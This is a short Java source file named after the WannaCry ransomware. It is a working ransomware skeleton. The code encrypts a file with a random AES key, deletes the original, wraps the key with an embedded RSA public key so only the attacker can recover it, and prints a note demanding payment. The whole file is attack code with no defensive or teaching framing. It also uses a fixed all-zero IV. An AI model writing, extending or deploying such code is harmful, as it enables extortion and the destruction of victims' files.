import java.io.File;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.KeyFactory;
import java.security.PublicKey;
import java.security.spec.X509EncodedKeySpec;
import java.util.Base64;

import javax.crypto.Cipher;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.IvParameterSpec;

public class WannaCry {


    private static final String MASTER_PUBLIC_KEY =
            "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqW9Skh563WZyyNnXOz3kK8QZpuZZ3rIwnFpP"
                    + "qoymMIiHlLBfvDKlHzw1xWFTqISBLkgjOCrDnFDy/LZo8hTFWdXoxoSHvZo/tzNkVNObjulneQTy8TXd"
                    + "tcdPxHDa5EKjXUTjseljPB8rgstU/ciFPb/sFTRWR0BPb0Sj0PDPE/zHW+mjVfK/3gDT+RNAdZpQr6w1"
                    + "6YiQqtuRrQOQLqwqtt1Ak/Oz49QXaK74mO+6QGtyfIC28ZpIXv5vxYZ6fcnb1qbmaouf6RxvVLAHoX1e"
                    + "Wi/s2Ykur2A0jho41GGXt0HVxEQouCxho46PERCUQT1LE1dZetfJ4WT3L7Z6Q6BYuQIDAQAB";

    public static void main(String[] args) throws Exception {

        KeyGenerator kg = KeyGenerator.getInstance("AES");

        kg.init(256);

        SecretKey aesKey = kg.generateKey();

        byte[] fileData = Files.readAllBytes(Paths.get("test.txt"));

        byte[] iv = new byte[16];

        IvParameterSpec ivSpec = new IvParameterSpec(iv);

        Cipher aesCipher = Cipher.getInstance("AES/CBC/PKCS5Padding");

        aesCipher.init(Cipher.ENCRYPT_MODE, aesKey, ivSpec);

        byte[] encryptedFile = aesCipher.doFinal(fileData);

        Files.write(Paths.get("test.txt.cry"), encryptedFile);

        new File("test.txt").delete();

        byte[] keyBytes = Base64.getDecoder().decode(MASTER_PUBLIC_KEY);

        X509EncodedKeySpec keySpec = new X509EncodedKeySpec(keyBytes);

        KeyFactory kf = KeyFactory.getInstance("RSA");
        PublicKey masterPubKey = kf.generatePublic(keySpec);

        Cipher rsaCipher = Cipher.getInstance("RSA/ECB/PKCS1Padding");

        rsaCipher.init(Cipher.ENCRYPT_MODE, masterPubKey);

        byte[] encryptedAESKey = rsaCipher.doFinal(aesKey.getEncoded());

        Files.write(Paths.get("aes.key"), encryptedAESKey);


        System.out.println(
                "Dear User! Please note that your files have now been encrypted.\n" +
                        "To recover your files we ask you to follow the instructions\n" +
                        "on the website below to arrange a small payment."
        );
    }
}
